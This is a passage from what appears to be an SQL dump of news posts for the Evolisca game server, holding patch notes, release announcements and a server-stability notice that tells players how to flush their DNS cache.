Penguins</p>\r\n</li>\r\n</ul>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Vial of skull remover to shop for 60 Star Coins</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Added 3 new hourly bosses to 1200+ area</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Added 3 new hourly bosses to 1200+ area</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Added new items from 1200+ (legs - boots - shield -helmet - mount - outfit - random items box - charms) to the new hourly bosses, glooth bomb, raid bosses and task bosses from 1200+</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Penguin raid parchment reward to chest</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">10% chance for mana and life leech</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Spawn parchment, it will give you 1 hour to a private spawn with monster good exp</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Giant topaz, these items can grant you 5 talent points, you can use it 5x</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Evolisca healing rune and evolisca spirit rune for ek and rp in store.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- NPC \"Zin\" in Wexclaw Hunt for Ghost Blade outfit</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- 1 Minute at trainer now gives 3 minutes of Stamina</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- New Exeta Atio Res for Lv.600 for EK</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- New mount &amp; outfit item box</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Added NPC \"Zin\" in Vexclaw Hunt for Ghost Blade outfit</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Game Recorder: As we received many reports by players on players regarding breaking the rules, we decided to add game Packets Recorder which won\'t record anything personal and it only records your character name/position/ip/multi clients kills/deaths and interactions (Position wise</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- There is nothing personal being recorded, the data being saved is just to help in defining bug abusing, exploits and breaking the rules.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Spells of level 1100 -1500 for mages has increased in range.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Talents system has been reworked!</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Single Target spells is now stronger than AOE spells.</p>\r\n</li>\r\n</ul>\r\n<p style=\"text-align: center;\">&nbsp;</p>\r\n<h2 dir=\"ltr\" style=\"text-align: center;\"><span style=\"color: #ffff00;\">Modified</span></h2>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Dwarven Legs quest</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Task Boss charges</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Lady Menna&rsquo;s Statue</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Fixed &amp; added new tasks</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Northern pikes Regen time</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- All reported map bugs</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Wanda Fish</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Death Mage boss cooldown</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Raid items will no longer drop in houses</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Hero tasks that shows 0 exp</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- &ldquo;Able to walk through people in DP&rdquo;</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Market bugs reported.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- 820 weapon quest bugs</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Glooth Bomb &amp; Raid Boss loot issues</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Elf attack range</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Shop to not show owned items</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Tooltip to show upgraded stats (when used stones to upgrade items)</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Nnpc dialogues</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- &ldquo;inspect&rdquo; to display correct stats</p>\r\n</li>\r\n</ul>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- The crash issues</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Mana/Health regeneration in inspect window to show regeneration from charms</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Party with 2 players to increase gaining exp up to 25%, above 3 it will&nbsp;</p>\r\n</li>\r\n</ul>\r\n<p dir=\"ltr\" style=\"text-align: center;\">be 40%</p>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Market buying stacks</p>\r\n</li>\r\n</ul>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Daily box time to reset with daily quest time.</p>\r\n</li>\r\n</ul>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- \"Look\" prices.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Damage increase and reduction from wanda fish( from 10% to 5%).</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Max reduction talent change for each vocation{knight max 30% - rp 25% - mage 20%}.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- We made a free reset to all talent points for all players @everyone</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Made multiple optimizations to adjust performance.</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- 1200 Equipment can be sold with the sceptre now.</p>\r\n</li>\r\n</ul>\r\n<p style=\"text-align: center;\"><br /><br /></p>\r\n<h2 dir=\"ltr\" style=\"text-align: center;\"><span style=\"color: #ffff99;\">Buffed</span></h2>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Cursed Chest loot</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Loot chance from monsters</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Spell Damage for all Vocations</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Exp Gain from green Stamina</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- All loot chance</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Exp from monsters while Beta</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Time limit for World Boss kill from 15 to 30 minutes</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Monster spawn in (Grim Reaper, Hellfire Fighter, Serpents, Dragon&nbsp;</p>\r\n</li>\r\n</ul>\r\n<p dir=\"ltr\" style=\"text-align: center;\">Lord, Hydra, Ghastly Dragons, Undeads, Lizard Chosen &amp; Hideous Fungus)</p>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Monsters amount in 1200+ hunts, and Dawn Strayer aswell</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Talent tokens chance from task bosses</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Draptor &amp; Stampor density</p>\r\n</li>\r\n</ul>\r\n<p style=\"text-align: center;\"><br /><br /></p>\r\n<h2 dir=\"ltr\" style=\"text-align: center;\"><span style=\"color: #ff6600;\">Nerfed</span></h2>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Monster density in last mission from Captain Jack</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Mana cost for Lv.500 AoE Spells</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Khlfawey&rsquo;s stamina refiller to 50 Online Points</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Fishing exhaust from 3 to 1 minute</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Global Boost price</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Mana Potion price</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Monster requirement in upgraded spell quest</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Monster requirement in promotion quest</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Fishing rod prices from Alissa</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Upgrade stone p rice to 15 Star coins</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Johnny&rsquo;s premium to 2 Gold nuggets &amp; 2 Star Coin</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Monster amount in 1k+ quest</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Damage &amp; HP of monsters in Lv.1200 Armor Quest</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Damage &amp; HP of Ghazbaran</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Gold Nugget &amp; Star Coin from 500/100 to 100/50 (Lv.1200 Neck Quest)</p>\r\n</li>\r\n</ul>\r\n<p style=\"text-align: center;\">&nbsp;</p>\r\n<h2 dir=\"ltr\" style=\"text-align: center;\"><span style=\"color: #ff0000;\">Removed</span></h2>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Exp &amp; Loot potions from store and added in shop</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- All immunity types from monsters</p>\r\n</li>\r\n</ul>\r\n<p style=\"text-align: center;\">&nbsp;</p>', 1, 1704843484, 1, 6497, 6497, 1704845261, '0', '', 'images/news/announcement.jpg', 0),
(57, 'Official Release is coming soon!', '<p style=\"text-align: center;\">Official Release is finally here!</p>\r\n<p style=\"text-align: center;\">Thanks to everybody contributed with his time, feedbacks and suggestions the beta went more successful that expected, We are happy to announce that the official release is on door! See you in-game on 8th of march, don\'t miss an extra ordinary release where everything was made together by players and staff!<strong><img src=\"https://i.imgur.com/z0Tltid.png\" alt=\"\" width=\"713\" height=\"401\" /></strong></p>', 1, 1709160707, 1, 6472, 6472, 1709160751, '0', '', 'images/news/announcement.jpg', 0),
(58, 'Official Release is Tomorrow!', '<p style=\"text-align: center;\"><img src=\"https://i.imgur.com/VJJKQfc.png\" alt=\"\" width=\"667\" height=\"1778\" /></p>\r\n<p>Welcome to the first official release for Evolisca, a full RPG experience where everything you gain/lose directly impacts your character strength! Evolisca Promised and proofed to the community that we the development team cares about the game, daily fixes and updates and discussions on every feedback or suggestion by any player enjoying our server, 2 years of development finally getting to the light. Evolisca features multiple systems to improve the game\'s quality and hunting experience, many quality of life improvements were made during beta thanks to our awesome community we could improve much more than expected and maintain the server at a stable state since the first week in beta.</p>\r\n<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/oVjDttL.jpeg\" alt=\"\" width=\"702\" height=\"401\" /></p>\r\n<p>It is never late to join us, Wiki &amp; friendly community makes it easier to progress and enjoy your time!<br /><br />Ps: Re-download of the client is necessary to prevent issues as we made multiple changes in the BETA version client, make sure you are using the official release one (Contains auto-updater)</p>', 1, 1709812937, 3, 6464, 6464, 1709813364, '52', '', 'images/news/announcement.jpg', 0),
(59, 'Update on major changes in our server!', '<p><span style=\"color: beige; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\">The latest game update brings a plethora of new content, fixes, and improvements:</span><br /><br /><span style=\"font-weight: bold; color: beige; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\">New Content and Features:</span></p>\r\n<ul style=\"margin-top: 1em; margin-bottom: 1em; overflow: hidden; color: beige; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\">\r\n<li>Introducing two new dungeons for players at levels 2000 and 2500, with loot conveniently visible within the in-game window.</li>\r\n<li>\r\n<p>A new spawn at level 1200 has been added, alongside two additional spawns in the 2000 level range.</p>\r\n</li>\r\n</ul>\r\n<p><img src=\"https://i.imgur.com/jFePUPY.png\" alt=\"\" width=\"365\" height=\"221\" /></p>\r\n<p><img src=\"https://i.imgur.com/6c709PE.png\" alt=\"\" width=\"362\" height=\"190\" /></p>\r\n<ul style=\"margin-top: 1em; margin-bottom: 1em; overflow: hidden; color: beige; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\">\r\n<li>\r\n<p>Players can now encounter the Spirit of Purity within one of the new 2000-level spawns, which can be tamed for a reward of 2 talent points.</p>\r\n</li>\r\n<li>\r\n<p>A new NPC quest at level 2000 grants increased healing and mana from all runes, extending to corresponding spawns.</p>\r\n</li>\r\n<li>\r\n<p>A new proxy system has been implemented with a North America server based in Canada to enhance connection stability and reduce latency.</p>\r\n</li>\r\n</ul>\r\n<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/J0S95Yx.png\" alt=\"\" width=\"200\" height=\"274\" /></p>\r\n<ul style=\"margin-top: 1em; margin-bottom: 1em; overflow: hidden; color: beige; font-family: \'Segoe UI\', \'Helvetica Neue\', Helvetica, Roboto, Oxygen, Ubuntu, Cantarell, \'Fira Sans\', \'Droid Sans\', sans-serif; font-size: 15px;\">\r\n<li>\r\n<p>Autoloot has been adjusted to prevent infinite slots, ensuring fair gameplay.</p>\r\n</li>\r\n<li>\r\n<p>The Penguin Event Teleport duration has been extended to 5 minutes, with the penguin summon occurring after 3 minutes for improved event participation.</p>\r\n</li>\r\n<li>\r\n<p>Non-PvP areas have been improved to allow more players to attack bosses, fostering greater engagement in PvE content.</p>\r\n</li>\r\n<li>\r\n<p>Market pages have been optimized for smoother functionality.</p>\r\n</li>\r\n<li>\r\n<p>Client and bot performance have been enhanced for a better overall gaming experience.</p>\r\n</li>\r\n<li>\r\n<p>A critical bug allowing the equipping of unowned cosmetics has been fixed, ensuring fair cosmetic usage.</p>\r\n</li>\r\n<li>\r\n<p>Various minor map bugs have been addressed for a more polished gaming environment.</p>\r\n</li>\r\n</ul>\r\n<p><span style=\"color: beige;\">These updates aim to enrich gameplay, address bugs, and create a more enjoyable experience for all players.</span></p>', 1, 1711770746, 1, 7533, 7536, 1714093299, '0', '', 'images/news/announcement.jpg', 0),
(60, 'Minor Client Patch', '<p>Some adjustments has been added into client modules aiming to increase QoL &amp; reduce bugs.</p>\r\n<p>Client Update:</p>\r\n<p>&nbsp; &nbsp; &nbsp;- You can buy from tokens shop with star coins from bank.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Token shop allows you to buy with cout for stackable objects.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Market Now contains sorting options and won\'t change page after purchase anymore.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Bank won\'t allow starcoins withdrawal as long as you don\'t have enough cap for it (star &amp; gold)</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Market offers will only appear with its real price now.</p>\r\n<p><img src=\"https://i.imgur.com/BAuRwbj.png\" alt=\"\" width=\"474\" height=\"114\" /></p>\r\n<p>To sort market offers you have to click on the sort option available from the table details row.<br /><br /><em><strong><span style=\"color: #ff0000;\">Note: Please make sure to update your client before playing to prevent any further issues due to compatibility between the old version &amp; new version of client modules configuration.</span></strong></em></p>', 1, 1715844376, 1, 7533, 7536, 1715850769, '0', '', 'images/news/announcement.jpg', 0),
(61, 'Season 2 - Official Release [25/11/2024]', '<p style=\"text-align: center;\"><iframe src=\"//www.youtube.com/embed/SLfjG2cXfZM\" width=\"560\" height=\"314\" allowfullscreen=\"allowfullscreen\"></iframe></p>\r\n<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/ffQ2dJF.png\" alt=\"\" width=\"695\" height=\"1449\" /></p>\r\n<p><strong>Evolisca Season 2</strong></p>\r\n<p>The Ultimate Adventure Begins on November 25, 2024!</p>\r\n<p>The wait is over&mdash;Evolisca is back and better than ever! Season 2 is a game-changer, built entirely around what you, the players, asked for. Prepare for electrifying adventures with upgraded Hunting Systems, a deeper Talents Customization, and thrilling, reimagined Dungeons that will push your skills to the limit.</p>\r\n<p>We&rsquo;ve overhauled the Reward System, delivering treasure that truly feels earned, while the enhanced Checkpoint System ensures smoother progression. With fresh visuals, a refined UI, and captivating environments, the game has never been this immersive. Whether you&rsquo;re crafting the perfect build or teaming up with allies, every moment feels meaningful.</p>\r\n<p>What sets Evolisca apart is its commitment to fairness&mdash;there&rsquo;s no pay-to-win here. Everything from epic gear to stunning cosmetics is achieved through your own skill and dedication.</p>\r\n<p>Launching on November 25, 2024, this is your chance to conquer, explore, and become a legend. The countdown has started&mdash;are you ready to shape your destiny?</p>', 1, 1717007216, 1, 7533, 7533, 1732121197, '0', '', 'images/news/announcement.jpg', 0),
(62, 'Stability Regained!', '<h2><strong>Stability Regained!</strong></h2>\r\n<p>Our server is now fully secured, ensuring that it is impervious to any attacks. This significant upgrade required a brief downtime of 3 hours to implement vital enhancements to our server protocols. As a token of our appreciation for your patience and support, we are activating elevated boosts for the next 3 hours!</p>\r\n<h3><strong>This change offers:</strong></h3>\r\n<ul>\r\n<li>Automatic proxy connection to one of our 5 servers in different regions.</li>\r\n<li>Better latency for all players, especially in the US &amp; America\'s regions.</li>\r\n</ul>\r\n<h3><strong><span style=\"color: #b8312f;\">Important Note:</span></strong></h3>\r\n<p>Make sure to update your client to allow login. DNS propagation can take a while (restart your PC) and follow these instructions to reset the DNS cache on your PC:</p>\r\n<ol>\r\n<li>Run CMD as Administrator.</li>\r\n<li>Write the following command: <code>ipconfig /flushdns</code> and press Enter.</li>\r\n<li>Restart your PC again.</li>\r\n<li>Try to connect or open the website. If the website works, the updater will work as well.</li>\r\n</ol>\r\n<p>Your adventures are now safer than ever, and nothing stands in the way of your journey. <strong>Stay tuned&mdash;more exciting updates are just around the corner!</strong></p>\r\n<p>&nbsp;</p>\r\n<p><strong>We have raised boosts to reimburse the downtime, thank you for your patience and support.</strong></p>\r\n<p><img src=\"https://i.imgur.com/KdRt2ZU.png\" alt=\"\" width=\"70\" height=\"294\" /></p>', 1, 1732680279, 1, 7533, 0, 0, '0', '', '', 1),
(63, 'Patch #1 + #2 Notes', '<p><strong>Patch Notes: Gameplay Adjustments</strong></p>\r\n<p><strong>Non-PvP Player Restrictions</strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Non-PvP players are now restricted from using experience or loot potions.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- They will no longer benefit from global experience or global loot bonuses.</p>\r\n<p><strong>Grizzly Adams Task Reset</strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp;- All tasks assigned by Grizzly Adams have been reset for all players, providing a fresh start.</p>\r\n<p><strong>New Talent Feature &ndash; <em>Super Reduction</em></strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp;- A new talent, <em>Super Reduction</em>, will be introduced starting tomorrow after the server save (SS).</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Each <em>Super Reduction</em> talent costs 10 talent points and integrates with the <em>Damage Reduction</em> system.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- This new talent provides a 1% damage reduction per investment.</p>\r\n<p><strong>Damage Reduction Talent Reset</strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp;- All <em>Damage Reduction</em> talents have been reverted to the previous system.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Each <em>Damage Reduction</em> talent now costs 1 talent point.</p>\r\n<p><strong>Elite Knight Update</strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp; - A new spell, <em>Exeta Atio Res</em>, has been introduced exclusively for Elite Knights.</p>\r\n<p>&nbsp; &nbsp; &nbsp; - This spell enables Elite Knights to transform ranged monsters into melee monsters during combat, offering a strategic advantage.</p>\r\n<p><strong>Level Floor Implementation</strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp; - Players can no longer drop below level 8, ensuring a baseline progression level is maintained.</p>\r\n<p><strong>Bug Fixes</strong>:</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Fixed all known bugs related to Grizzly Adams tasks.</p>\r\n<p>&nbsp; &nbsp; &nbsp;- Addressed all reported map bugs to improve overall gameplay stability.</p>\r\n<p>&nbsp;</p>\r\n<p>These updates focus on enhancing gameplay balance, introducing new mechanics, and resolving long-standing issues.</p>', 1, 1732866872, 1, 7533, 7536, 1732881486, '0', '', 'images/news/announcement.jpg', 1),
(64, 'Patch #2 adjustment notes.', '<p><strong>Client Update Notes:</strong></p>\r\n<p>1. <strong>Tasks System Fix:</strong></p>\r\n<p style=\"padding-left: 30px;\">- Fixed issues with the task system.</p>\r\n<p style=\"padding-left: 30px;\">- All tasks have been reset for all players.</p>\r\n<p>2. <strong>New Feature: Footprints</strong></p>\r\n<p style=\"padding-left: 30px;\">Added a footprints feature for enhanced gameplay visuals.</p>\r\n<p>3. <strong>Golden Scroll Adjustments:</strong></p>\r\n<p style=\"padding-left: 30px;\">- <strong>Extra on Sell:</strong> Now fully functional.</p>\r\n<p style=\"padding-left: 30px;\">- <strong>Discount on Malak Prices:</strong></p>\r\n<p style=\"padding-left: 30px;\">- Discounts apply correctly during purchases.</p>\r\n<p style=\"padding-left: 30px;\">- Fixed a display issue where the description showed the undiscounted price instead of the amount actually paid.</p>\r\n<p>4. <strong>Fish Description Fix:</strong></p>\r\n<p style=\"padding-left: 30px;\">- Corrected and updated fish descriptions.</p>\r\n<p>5. <strong>Life/Mana Leech Updates:</strong></p>\r\n<p style=\"padding-left: 30px;\">- Life and mana leech now activate based on the percentage displayed in your inspect window.</p>\r\n<p>6. <strong>Talent Adjustments: </strong></p>\r\n<p style=\"padding-left: 30px;\"><strong><strong>- <strong>Damage Reduction Talent:</strong> </strong></strong></p>\r\n<p style=\"padding-left: 60px;\"><strong><strong>- Increased reduction values for all vocations: </strong></strong></p>\r\n<p style=\"padding-left: 90px;\"><strong><strong>- Mage: <strong>20%</strong> </strong></strong></p>\r\n<p style=\"padding-left: 90px;\"><strong><strong>- Paladin: <strong>20%</strong> </strong></strong></p>\r\n<p style=\"padding-left: 90px;\"><strong><strong>- Knight: <strong>30%</strong> </strong></strong></p>\r\n<p style=\"padding-left: 90px;\"><strong><strong>- Set <strong>Super Reduction</strong> to <strong>20%</strong> for all vocations.</strong></strong></p>\r\n<p style=\"padding-left: 90px;\"><strong><strong>-&nbsp;<strong>Capacity Talent by Level:</strong> - Level 500&ndash;800: Increased to <strong>120 cap</strong>. - Level 800&ndash;1100: Increased to <strong>180 cap</strong>.</strong></strong></p>\r\n<p style=\"padding-left: 90px;\">&nbsp;</p>\r\n<p><strong><strong>(Update your clients to prevent any issues when trying to login)</strong></strong></p>', 1, 1732956927, 1, 7533, 7533, 1732957014, '0', '', 'images/news/announcement.jpg', 1),
(65, 'Patch #3 notes.', '<p><strong><span style=\"text-decoration: underline;\">Exciting Updates and Improvements for Our RPG World!</span></strong></p>\r\n<p>We&rsquo;re thrilled to announce a series of updates that are sure to enhance your gaming experience. Here&rsquo;s what&rsquo;s new:</p>\r\n<h3>&nbsp;</h3>\r\n<p><strong><span style=\"text-decoration: underline;\">Stamina Gain Just Got Smarter!</span></strong></p>\r\n<p>Players will now regenerate stamina in the following scenarios:</p>\r\n<p>&nbsp; - While offline.</p>\r\n<p>&nbsp; - While in training areas.</p>\r\n<p>This long-requested feature is fully implemented and live!</p>\r\n<h3>&nbsp;</h3>\r\n<p><strong><span style=\"text-decoration: underline;\">Improved Hunting and Combat Mechanics</span></strong></p>\r\n<p><strong>&nbsp; - Increased EXP for Tiny Spawns:</strong> Navigating those hard-to-move areas just got more rewarding. Experience gains are now boosted, including fixes for the Stampor hunt.</p>\r\n<p><strong>&nbsp; - Dynamic Penguins:</strong> Penguin health and defense now scale based on the number of players and their average level, ensuring a balanced challenge for all!</p>\r\n<p><strong>&nbsp; - Boosted Drops:</strong> Demodras and Old Widow now have an increased drop rate of 15%! (Thank you, Messo, for deciding this upgrade!)</p>\r\n<h3>&nbsp;</h3>\r\n<p><strong><span style=\"text-decoration: underline;\">PVP Enhancements</span></strong></p>\r\n<p><strong>&nbsp; - Last Man Standing (LMS):</strong> To keep it fair, only one character per IP is allowed during LMS events. No more multi-clienting &ndash; it\'s skill over numbers!</p>\r\n<p><strong>&nbsp; - AOE Spell Improvements:</strong></p>\r\n<p>&nbsp;&nbsp;&nbsp; - Paladins and Knights now enjoy increased AOE sizes to match Sorcerers and Druids in modern Tibia standards.</p>\r\n<p>&nbsp;&nbsp;&nbsp; - A level 700 spell AOE upgrade is live for all vocations, ensuring more impactful and thrilling combat!</p>\r\n<h3>&nbsp;</h3>\r\n<p><strong><span style=\"text-decoration: underline;\">New Full Minimap Integration!</span></strong></p>\r\n<p>&nbsp; - We&rsquo;ve added a <strong>full minimap</strong> to the client update, providing better navigation and exploration.</p>\r\n<blockquote><em>Please update your clients by restarting them to keep your minimap up to date.</em></blockquote>\r\n<h3>&nbsp;</h3>\r\n<p><strong><span 